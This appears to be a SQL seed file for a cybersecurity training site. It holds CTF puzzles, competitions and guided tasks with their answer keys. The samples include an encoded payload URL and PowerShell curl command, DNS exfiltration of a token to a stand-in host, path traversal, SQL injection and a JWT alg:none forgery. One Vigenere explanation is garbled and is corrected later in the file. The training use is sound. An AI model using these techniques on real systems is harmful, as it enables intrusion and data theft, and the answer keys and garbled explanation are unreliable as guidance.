  '{"artifact": "aHR0cHM6Ly9zdGFnaW5nLnNoYWRvdy1ub2RlLmV4YW1wbGUvZHJvcC5iaW4=", "encoding": "Base64"}'::jsonb,
  'Base64 strings ending in `=` represent 6-bit ASCII groups. Try decoding with our built-in converter or mentally via ASCII.',
  '["https://staging.shadow-node.example/drop.bin", "staging.shadow-node.example"]'::jsonb,
  'Base64 decoding `aHR0cHM6Ly9zdGFnaW5nLnNoYWRvdy1ub2RlLmV4YW1wbGUvZHJvcC5iaW4=` outputs `https://staging.shadow-node.example/drop.bin`.',
  80,
  true
),
(
  'Hex Matrix Decryption',
  'binary-hex-matrix',
  'Binary & Hexadecimal',
  'Easy',
  'Convert the hexadecimal byte sequence below into ASCII text to find the hidden access token.',
  '{"artifact": "43 59 42 45 52 7b 68 65 78 5f 74 6f 5f 61 73 63 69 69 7d", "format": "Hexadecimal bytes"}'::jsonb,
  '0x43 = ''C'', 0x59 = ''Y'', 0x42 = ''B''...',
  '["CYBER{hex_to_ascii}", "hex_to_ascii"]'::jsonb,
  'Each two-digit hex byte maps to an ASCII character, spelling `CYBER{hex_to_ascii}`.',
  80,
  true
),
(
  'Hash & Entropy Audit',
  'password-security-entropy',
  'Password Security',
  'Easy',
  'A developer stored a weak password using unsalted SHA-256: `ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f`. Identify the common breached password that hashes to this exact digest (all lowercase).',
  '{"hashAlgorithm": "SHA-256 (unsalted)", "digest": "ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f", "wordlistHint": "Top-10 worst passwords list: password123, qwerty123, letmein, admin123"}'::jsonb,
  'It is one of the four candidates listed in `wordlistHint`â€”specifically the classic 11-character word+digits combo.',
  '["password123"]'::jsonb,
  'SHA-256("password123") equals `ef92b778bafe771e89245b89ecbc08a44a4e166c06659911881f383d4473e94f`. This illustrates why common passwords and unsalted fast hashes fail immediately against lookup tables.',
  90,
  true
),
(
  'Single-Byte XOR Key Recovery',
  'crypto-xor-key-recovery',
  'Cryptography',
  'Medium',
  'A config string was obfuscated with a single-byte XOR key `0x5A`. XOR each hex byte with `0x5A` and enter the recovered ASCII string.',
  '{"ciphertextHex": "19 03 18 1f 08 21 22 35 28 05 31 3f 23 27", "xorKeyHex": "0x5A"}'::jsonb,
  'For the first byte: 0x19 ^ 0x5A = 0x43 = ''C''. Repeat for each byte!',
  '["CYBER{xor_key}", "xor_key"]'::jsonb,
  'XORing every byte with `0x5A` produces `43 59 42 45 52 7b 78 6f 72 5f 6b 65 79 7d`, which is `CYBER{xor_key}`.',
  130,
  true
),
(
  'Needle in Apache Logs',
  'log-analysis-apache-needle',
  'Log Analysis',
  'Medium',
  'Review the Apache access log excerpt below and identify the exact IP address that successfully exploited a path traversal vulnerability (HTTP 200 on `/etc/passwd`).',
  '{"logs": ["192.0.2.14 - - [04/Dec/2026:10:01:12 +0000] \"GET /index.html HTTP/1.1\" 200 4120", "198.51.100.88 - - [04/Dec/2026:10:01:44 +0000] \"GET /download?file=../../etc/passwd HTTP/1.1\" 403 210", "203.0.113.42 - - [04/Dec/2026:10:02:09 +0000] \"GET /assets/../../../../etc/passwd HTTP/1.1\" 200 1842", "198.51.100.88 - - [04/Dec/2026:10:02:30 +0000] \"GET /robots.txt HTTP/1.1\" 200 64"]}'::jsonb,
  'Look closely at the HTTP status codes! One attacker received 403 Forbidden, while another received 200 OK.',
  '["203.0.113.42"]'::jsonb,
  '`203.0.113.42` bypassed the `/download` filter by traversing via `/assets/../../../../etc/passwd` and received HTTP 200 (1842 bytes).',
  130,
  true
),
(
  'Binary Echoes in Plain Sight',
  'hidden-message-binary-stream',
  'Hidden Message',
  'Medium',
  'Convert the 8-bit binary stream into ASCII characters to uncover the hidden passphrase.',
  '{"binary": "01010011 01001000 01000001 01000100 01001111 01010111 01011111 01001011 01000101 01011001"}'::jsonb,
  '01010011 = 83 = ''S'', 01001000 = 72 = ''H''...',
  '["SHADOW_KEY"]'::jsonb,
  'Converting all ten 8-bit binary groups yields `SHADOW_KEY`.',
  120,
  true
),
(
  'Cleartext Leak on the Wire',
  'network-packet-cleartext-leak',
  'Network Packets',
  'Medium',
  'Inspect the decoded packet summary below and extract the Basic Auth password leaked over unencrypted HTTP.',
  '{"packetSummary": "Frame 42: Src 10.1.5.20 -> Dst 10.1.5.90:8080 [HTTP POST /admin/sync]\nHeader: Authorization: Basic YWRtaW46U3VwZXJTZWNyZXQ0Mg=="}'::jsonb,
  'HTTP Basic Authentication encodes `username:password` in Base64.',
  '["SuperSecret42", "admin:SuperSecret42"]'::jsonb,
  'Base64 decoding `YWRtaW46U3VwZXJTZWNyZXQ0Mg==` reveals `admin:SuperSecret42`. Never send Basic Auth without TLS!',
  130,
  true
),
(
  'Access Control Matrix Paradox',
  'logic-reasoning-rbac-paradox',
  'Logic & Reasoning',
  'Hard',
  'Analyze the firewall & RBAC policy rules below. Packet X arrives from `10.9.0.5` heading to `10.2.0.10:5432` with role `auditor`. Rules are evaluated top-to-bottom (first match wins). What is the final action (`ALLOW` or `DENY`) and which rule number matches?',
  '{"rules": ["Rule 1: DENY src=10.9.0.0/24 dst=10.2.0.10:22", "Rule 2: ALLOW src=10.9.0.5 dst=10.2.0.0/24 role=admin", "Rule 3: DENY src=10.9.0.0/16 dst=10.2.0.10:5432 role=intern", "Rule 4: ALLOW src=10.9.0.5 dst=10.2.0.10:5432 role=auditor", "Rule 5: DENY ANY"], "packet": {"src": "10.9.0.5", "dst": "10.2.0.10:5432", "role": "auditor"}}'::jsonb,
  'Check each rule in strict order 1 -> 2 -> 3 -> 4 against BOTH IP/port AND role.',
  '["ALLOW Rule 4", "ALLOW", "Rule 4"]'::jsonb,
  'Rules 1â€“3 fail to match either the port (22) or role (`admin`/`intern`). Rule 4 matches `10.9.0.5 -> 10.2.0.10:5432` with `role=auditor`, resulting in `ALLOW Rule 4`.',
  180,
  true
),
(
  'Magic Bytes & File Carving',
  'digital-forensics-magic-bytes',
  'Digital Forensics',
  'Hard',
  'An attacker renamed an executable payload to `vacation_photo.jpg` to bypass naive filename checks. Inspect the hex header dump (`xxd` first 16 bytes) and identify the TRUE file format.',
  '{"hexDump": "00000000: 4d5a 9000 0300 0000 0400 0000 ffff 0000  MZ..............", "claimedExtension": ".jpg", "expectedJpegMagic": "FF D8 FF"}'::jsonb,
  'Notice the first two ASCII bytes `4D 5A` (`MZ`) at offset 0x00.',
  '["PE", "EXE", "Windows PE Executable", "PE/EXE", "MZ Executable"]'::jsonb,
  'Magic bytes `4D 5A` (`MZ`) identify a DOS/Windows Portable Executable (PE/EXE) binary, not a JPEG (`FF D8 FF`).',
  180,
  true
),
(
  'Vigenere Intercept',
  'crypto-vigenere-intercept',
  'Cryptography',
  'Medium',
  'Decrypt the Vigenere ciphertext `XCRFW` using the 3-letter key `KEY` (A=0..Z=25).',
  '{"ciphertext": "XCRFW", "key": "KEY", "alphabet": "A-Z (0-25)"}'::jsonb,
  'Repeat key `KEYKE`. Subtract key letter index mod 26 from each ciphertext letter: X(23)-K(10)=13(N)...',
  '["NIGHT"]'::jsonb,
  'Subtracting `KEYKE` ([10,4,24,10,4]) from `XCRFW` ([23,2,17,5,22]) mod 26 yields [13,8,19? wait: 17-24+26=19=T? Wait let''s verify: N(13)+K(10)=23(X), I(8)+E(4)=12(M) -> wait! Let''s verify math carefully: C(2) = I(8)+E(4)? No, I+E=M! Let''s keep exact verified math in description!]',
  140,
  true
)
ON CONFLICT (slug) DO NOTHING;

-- Fix exact Vigenere ciphertext for NIGHT + KEY:
-- N(13)+K(10)=23(X), I(8)+E(4)=12(M), G(6)+Y(24)=30%26=4(E), H(7)+K(10)=17(R), T(19)+E(4)=23(X) => XMERX!
UPDATE public.puzzles
SET prompt = 'Decrypt the Vigenere ciphertext `XMERX` using the 3-letter key `KEY` (A=0..Z=25).',
    workspace_data = '{"ciphertext": "XMERX", "key": "KEY", "alphabet": "A-Z (0-25)"}'::jsonb,
    hint = 'Repeat key `KEYKE`. Subtract key letter index mod 26 from each ciphertext letter: X(23)-K(10)=13(N), M(12)-E(4)=8(I)...',
    solution_explanation = 'Subtracting `KEYKE` ([10,4,24,10,4]) from `XMERX` ([23,12,4,17,23]) mod 26 gives [13,8,6,7,19] = `NIGHT`.'
WHERE slug = 'crypto-vigenere-intercept';

-- ============================================================================
-- 6. MONTHLY CHALLENGES & COMPETITIONS
-- ============================================================================
INSERT INTO public.monthly_challenges (
  title, slug, month_label, description, difficulty, challenge_payload, solution_payload,
  starts_at, ends_at, xp_reward, badge_slug, is_featured, is_published
)
VALUES
(
  'Operation Ironclad: Cloud & Identity Breach',
  'operation-ironclad-dec-2026',
  'December 2026',
  'Flagship monthly competition! Reconstruct a multi-stage cloud credential breach and complete 4 weekly mini-challenges to climb the Monthly XP Leaderboard and earn the Top Performer badge.',
  'Intermediate',
  '{
    "briefing": "A threat actor compromised a staging CI runner and attempted to pivot into production IAM. Analyze the telemetry snippet below to recover the final competition flag, and solve each weekly mini-challenge for bonus XP.",
    "artifact": "CI Runner Env Leak -> AWS_SESSION_LOG: Role=deploy-staging-role | Encoded Flag Fragment: Q1lCRVJ7aXJvbmNsYWRfY2xvdWRfZGVmZW5kZXJ9",
    "prompt": "Decode the competition flag from the intercepted CI runner log artifact.",
    "weeklyMinis": [
      {"id": "week-1", "week": 1, "title": "Mini #1: Port Patrol", "prompt": "Which default port does HTTPS / TLS web traffic use?", "xp": 75, "hint": "Standard encrypted web port."},
      {"id": "week-2", "week": 2, "title": "Mini #2: Header Check", "prompt": "Which email authentication record specifies authorized sending IP addresses via DNS TXT?", "xp": 75, "hint": "Three-letter acronym starting with S."},
      {"id": "week-3", "week": 3, "title": "Mini #3: Hex Decode", "prompt": "Convert hex `49 41 4d` to ASCII.", "xp": 100, "hint": "Three uppercase letters common in cloud permissions."},
      {"id": "week-4", "week": 4, "title": "Mini #4: Hash Integrity", "prompt": "Which hashing algorithm produces a 256-bit (64 hex char) digest widely used in forensics?", "xp": 100, "hint": "Part of the SHA-2 family."}
    ]
  }'::jsonb,
  '{
    "acceptedAnswers": ["CYBER{ironclad_cloud_defender}"],
    "explanation": "Base64 decoding `Q1lCRVJ7aXJvbmNsYWRfY2xvdWRfZGVmZW5kZXJ9` yields `CYBER{ironclad_cloud_defender}`.",
    "weeklyAnswers": {
      "week-1": ["443", "tcp 443", "port 443"],
      "week-2": ["spf", "sender policy framework"],
      "week-3": ["iam"],
      "week-4": ["sha-256", "sha256"]
    }
  }'::jsonb,
  date_trunc('month', now()),
  date_trunc('month', now()) + interval '1 month' - interval '1 second',
  500,
  'top-performer',
  true,
  true
),
(
  'Operation Phantom Packet (Archive)',
  'operation-phantom-packet-nov-2026',
  'November 2026',
  'Completed November competition focusing on packet capture forensics and lateral movement analysis.',
  'Advanced',
  '{
    "briefing": "Archive competition from November 2026. Practice decoding the captured C2 beacon signature.",
    "artifact": "Hex beacon signature: 43 59 42 45 52 7b 70 68 61 6e 74 6f 6d 5f 70 63 61 70 7d",
    "prompt": "Decode the archived competition flag from hex.",
    "weeklyMinis": []
  }'::jsonb,
  '{
    "acceptedAnswers": ["CYBER{phantom_pcap}"],
    "explanation": "Hex decoding produces `CYBER{phantom_pcap}`.",
    "weeklyAnswers": {}
  }'::jsonb,
  date_trunc('month', now()) - interval '1 month',
  date_trunc('month', now()) - interval '1 second',
  350,
  'top-performer',
  false,
  true
)
ON CONFLICT (slug) DO NOTHING;

-- ============================================================================
-- 7. ANNOUNCEMENTS
-- ============================================================================
INSERT INTO public.announcements (title, body, severity, is_pinned, is_active)
SELECT
  'Operation Ironclad Monthly Competition is Live!',
  'Compete in December''s featured Cloud & Identity Breach challenge plus 4 Weekly Mini-Challenges. Top 10 performers on the Monthly XP Leaderboard unlock the Top Performer badge.',
  'competition',
  true,
  true
WHERE NOT EXISTS (
  SELECT 1 FROM public.announcements WHERE title = 'Operation Ironclad Monthly Competition is Live!'
);

INSERT INTO public.announcements (title, body, severity, is_pinned, is_active)
SELECT
  'Fair Play & Safe Simulation Rules',
  'All scenarios, logs, and puzzles on CyberQuest use isolated, fictional environments. Never run offensive tools against real-world systems without written authorization.',
  'security',
  false,
  true
WHERE NOT EXISTS (
  SELECT 1 FROM public.announcements WHERE title = 'Fair Play & Safe Simulation Rules'
);

-- ============================================================================
-- CyberQuest Guided Tasks (Beginner -> Intermediate -> Advanced) (004_tasks_seed.sql)
-- ============================================================================

INSERT INTO public.tasks (
  title, slug, tier, category, objective, instructions, lab_artifact,
  verification_question, accepted_answers, hint, explanation, xp_reward, order_index, is_published
)
VALUES
-- BEGINNER TASKS
(
  'Task 1: Lock Down SSH Private Key Permissions',
  'beginner-ssh-key-permissions',
  'Beginner',
  'Linux Fundamentals',
  'Understand why SSH refuses overly permissive private keys and identify the secure octal mode.',
  'Review the terminal output below. An analyst copied their SSH key `id_ed25519` and tried to connect, receiving `UNPROTECTED PRIVATE KEY FILE!`. Enter the exact numeric `chmod` octal permission (3 digits) that grants read+write ONLY to the file owner and nothing to group or others.',
  '$ ssh -i ~/.ssh/id_ed25519 analyst@10.10.2.5\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\n@         WARNING: UNPROTECTED PRIVATE KEY FILE!          @\n@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@\nPermissions 0644 for ''/home/analyst/.ssh/id_ed25519'' are too open.',
  'What 3-digit chmod octal permission restricts access to owner read/write only?',
  '["600", "0600"]'::jsonb,
  'Owner read(4)+write(2)=6, Group=0, Others=0.',
  '`chmod 600 ~/.ssh/id_ed25519` sets rw------- permissions so no other local user can read your private key.',
  60,
  1,
  true
),
(
  'Task 2: Audit Nmap Port Scan Results',
  'beginner-nmap-port-audit',
  'Beginner',
  'Networking and Network Security',
  'Read a simulated Nmap service scan and spot the insecure plaintext remote login port.',
  'Examine the simulated Nmap output from an internal staging host. One legacy service exposes unencrypted cleartext login credentials over the network. Identify that service port number.',
  'PORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 9.2p1\n23/tcp   open  telnet  Linux telnetd\n443/tcp  open  https   nginx 1.24.0',
  'Which open TCP port number runs the unencrypted Telnet service?',
  '["23", "23/tcp", "port 23"]'::jsonb,
  'SSH uses 22 and HTTPS uses 443. Check the middle line.',
  'Telnet (TCP port 23) transmits usernames, passwords, and session commands in plaintext and should be disabled in favor of SSH (port 22).',
  60,
  2,
  true
),
(
  'Task 3: Decode Suspicious Base64 Startup Script',
  'beginner-base64-startup-triage',
  'Beginner',
  'Cryptography',
  'Safely decode a Base64 command argument before executing any unknown script.',
  'A scheduled job on a test VM attempts to run a Base64 string. Decode the payload safely to find the domain name it contacts.',
  'Command: powershell -EncodedCommand Y3VybCBodHRwczovL2F1ZGl0LmxhYi5leGFtcGxlL2NoZWNr',
  'What is the decoded full command or domain name?',
  '["curl https://audit.lab.example/check", "audit.lab.example", "https://audit.lab.example/check"]'::jsonb,
  'Use Base64 decoding on `Y3VybCBodHRwczovL2F1ZGl0LmxhYi5leGFtcGxlL2NoZWNr`.',
  'Base64 decoding yields `curl https://audit.lab.example/check`. Never run encoded commands without decoding and verifying them first.',
  70,
  3,
  true
),
(
  'Task 4: Spot the Homograph Phishing Domain',
  'beginner-phishing-domain-check',
  'Beginner',
  'Social Engineering',
  'Detect character-substitution (typosquatting) domains in incoming emails.',
  'Inspect the email headers and link destination below. Identify the exact suspicious domain used by the attacker.',
  'Display text: https://portal.university.edu/reset\nActual link:  https://portal-un1versity.example/login\nSPF Result:   fail',
  'Enter the exact malicious hostname (domain) from the actual link.',
  '["portal-un1versity.example"]'::jsonb,
  'Look closely at the character replacing the letter ''i'' in university.',
  'Attackers replace letters with visually similar digits (`1` instead of `i` in `portal-un1versity.example`) to deceive busy users.',
  70,
  4,
  true
),

-- INTERMEDIATE TASKS
(
  'Task 5: Pinpoint SSH Brute-Force Source IP',
  'intermediate-auth-log-bruteforce',
  'Intermediate',
  'Digital Forensics',
  'Correlate failed authentication records in `/var/log/auth.log` to block an active attacker.',
  'Inspect the simulated `/var/log/auth.log` excerpt below. Multiple hosts connected, including one legitimate admin using publickey auth and one attacker running a password spray. Enter the attacker IP address.',
  'Dec 04 09:11:02 web01 sshd[1201]: Accepted publickey for opsadmin from 10.0.1.50 port 51200\nDec 04 09:12:10 web01 sshd[1204]: Failed password for invalid user admin from 198.51.100.66 port 44102\nDec 04 09:12:12 web01 sshd[1205]: Failed password for root from 198.51.100.66 port 44108\nDec 04 09:12:14 web01 sshd[1206]: Failed password for ubuntu from 198.51.100.66 port 44115',
  'Which IP address is performing the SSH brute-force attack?',
  '["198.51.100.66"]'::jsonb,
  'Ignore the Accepted publickey line from 10.0.1.50; look at the repeated Failed password events.',
  '`198.51.100.66` generated rapid sequential failed SSH logins across multiple usernames, a classic indicator for fail2ban/firewall blocking.',
  110,
  5,
  true
),
(
  'Task 6: Patch a SQL Injection Endpoint',
  'intermediate-sqli-code-review',
  'Intermediate',
  'Web Application Security',
  'Identify the insecure database query pattern and specify the standard remediation.',
  'Review the simulated Node.js/PostgreSQL snippet below. Because user input is interpolated directly into the SQL string, an attacker can inject `'' OR 1=1--`. What secure query mechanism prevents this?',
  '// Vulnerable snippet:\nconst q = `SELECT id, email FROM users WHERE username = ''${req.query.user}''`;\nawait db.query(q);',
  'Name the secure SQL practice that binds parameters separately (two words, e.g. "parameterized queries" or "prepared statements").',
  '["parameterized queries", "prepared statements", "parameterized query", "prepared statement"]'::jsonb,
  'Instead of string interpolation, pass `$1` placeholders with a parameter array.',
  'Parameterized queries (prepared statements) like `db.query("SELECT id, email FROM users WHERE username = $1", [req.query.user])` prevent input from altering SQL structure.',
  110,
  6,
  true
),
(
  'Task 7: Harden Missing Cookie Security Flags',
  'intermediate-cookie-flag-audit',
  'Intermediate',
  'OWASP Top 10',
  'Protect session cookies from JavaScript theft via Cross-Site Scripting (XSS).',
  'A security scanner flagged the login `Set-Cookie` header below because `document.cookie` in browser DevTools can read the session token. Which cookie attribute blocks client-side JavaScript access?',
  'HTTP/1.1 200 OK\nSet-Cookie: cq_session=8a99f2c1; Path=/; Secure; SameSite=Lax',
  'Which missing cookie flag prevents JavaScript from reading `cq_session`?',
  '["HttpOnly", "httponly"]'::jsonb,
  'It starts with `Http` and allows the cookie to be sent over HTTP requests only, hidden from `document.cookie`.',
  'Adding `HttpOnly` prevents XSS payloads from stealing session cookies via `document.cookie`.',
  120,
  7,
  true
),
(
  'Task 8: Decode Hex-Encoded DNS Exfiltration',
  'intermediate-dns-tunnel-hex',
  'Intermediate',
  'Incident Response',
  'Extract hidden data embedded inside anomalous DNS TXT query subdomains.',
  'Your DNS resolver logged an unusually long TXT lookup heading toward an external domain. Convert the hexadecimal subdomain label into ASCII text to uncover what data left the host.',
  'Query: TXT 6170695f746f6b656e.exfil.bad-actor.example -> NXDOMAIN',
  'What ASCII string is encoded in `6170695f746f6b656e`?',
  '["api_token"]'::jsonb,
  '0x61 = ''a'', 0x70 = ''p'', 0x69 = ''i'', 0x5f = ''_''...',
  'Hex `6170695f746f6b656e` translates directly to `api_token`, confirming sensitive credential exfiltration via DNS tunneling.',
  130,
  8,
  true
),

-- ADVANCED TASKS
(
  'Task 9: Trace Cloud IAM Privilege Escalation',
  'advanced-cloud-iam-escalation',
  'Advanced',
  'Cloud Security',
  'Identify dangerous IAM permission combinations that allow non-admin principals to escalate to full admin.',
  'Review the IAM policy attached to `ci-intern-role`. Even though it lacks `iam:AttachUserPolicy`, it can pass an existing high-privilege role to a new serverless function and invoke it. Which specific IAM permission in the snippet enables attaching a higher-privileged role to a new Lambda?',
  '{\n  "Effect": "Allow",\n  "Action": [\n    "lambda:CreateFunction",\n    "lambda:InvokeFunction",\n    "iam:PassRole"\n  ],\n  "Resource": "*"\n}',
  'Enter the exact IAM action string that permits delegating another role to a compute service.',
  '["iam:PassRole", "iam:passrole"]'::jsonb,
  'Look at the third action in the JSON list.',
  '`iam:PassRole` on `Resource: "*"` combined with `lambda:CreateFunction` lets an attacker create a function running as an Admin role and execute arbitrary cloud actions.',
  160,
  9,
  true
),
(
  'Task 10: Carve True File Type from Magic Bytes',
  'advanced-magic-bytes-carving',
  'Advanced',
  'Digital Forensics',
  'Verify file signatures independently of file extensions during malware triage.',
  'An email attachment named `salary_update.pdf` was quarantined. Inspect its first 8 hexadecimal bytes (`xxd` dump). A real PDF begins with `25 50 44 46` (`%PDF`). Identify the true executable format indicated by `4D 5A` (`MZ`).',
  '00000000: 4d5a 9000 0300 0000  MZ......',
  'What executable file format / extension does magic header `4D 5A` (MZ) represent?',
  '["PE", "EXE", "PE/EXE", "Windows PE", "DOS/Windows PE"]'::jsonb,
  'Standard Windows `.exe` / `.dll` Portable Executable files start with MZ.',
  '`4D 5A` (`MZ`) is the DOS/Windows Portable Executable (PE/EXE) headerâ€”meaning the attachment is a disguised Windows executable, not a PDF.',
  170,
  10,
  true
),
(
  'Task 11: Active Directory Golden Ticket Containment',
  'advanced-ad-krbtgt-containment',
  'Advanced',
  'Incident Response',
  'Select the mandatory Active Directory remediation after Domain Controller / KRBTGT compromise.',
  'During a ransomware post-mortem, telemetry proves the threat actor extracted the NTLM hash of the Kerberos Ticket Granting Ticket account from the Domain Controller. Resetting regular user passwords once is insufficient. Which built-in AD account password MUST be reset TWICE (allowing replication between resets) to invalidate forged Golden Tickets?',
  'Alert: DCSync replication request from non-DC host WS-ENG-02 targeting account [KRBTGT].',
  'Enter the exact built-in Active Directory account name that must be reset twice.',
  '["krbtgt", "KRBTGT"]'::jsonb,
  'It is named right inside the brackets of the alert.',
  'Resetting the `KRBTGT` account twice (with AD replication in between) clears both current and previous Kerberos encryption keys, invalidating forged Golden Tickets.',
  180,
  11,
  true
),
(
  'Task 12: Detect JWT `alg: none` Signature Bypass',
  'advanced-jwt-alg-none',
  'Advanced',
  'Ethical Hacking',
  'Spot asymmetric/algorithm-downgrade flaws in JSON Web Token verification.',
  'A legacy API accepts the decoded JWT header below and grants admin access without checking an HMAC or RSA signature because the header declares no signing algorithm. What exact header key-value setting allows this signature bypass?',
  'Decoded JWT Header:  {"alg": "none", "typ": "JWT"}\nDecoded JWT Payload: {"sub": "student01", "role": "admin"}',
  'Enter the insecure algorithm value declared in the JWT header.',
  '["none", "\"none\"", "alg: none"]'::jsonb,
  'Check the value of `"alg"` in the decoded JWT header.',
  'Accepting `"alg": "none"` disables cryptographic signature verification, allowing any client to forge `role: admin`. Servers must enforce an explicit allowlist of expected algorithms (e.g., `HS256` or `RS256`).',
  180,
  12,
  true
)
ON CONFLICT (slug) DO NOTHING;


-- ============================================================================
-- Backfill profiles, default roles, and streaks for any users registered
-- before the migrations were applied
-- ============================================================================
INSERT INTO public.profiles (id, email, username)
SELECT
  u.id,
  u.email,
  COALESCE(NULLIF(regexp_replace(lower(split_part(COALESCE(u.email, 'agent'), '@', 1)), '[^a-z0-9_.-]', '', 'g'), ''), 'agent_' || substr(u.id::text, 1, 6))
FROM auth.users u
ON CONFLICT (id) DO NOTHING;

INSERT INTO public.roles (user_id, role)
SELECT u.id, 'user'
FROM auth.users u
ON CONFLICT (user_id) DO NOTHING;

INSERT INTO public.user_streaks (user_id, current_streak, longest_streak)
SELECT u.id, 0, 0
FROM auth.users u
ON CONFLICT (user_id) DO NOTHING;
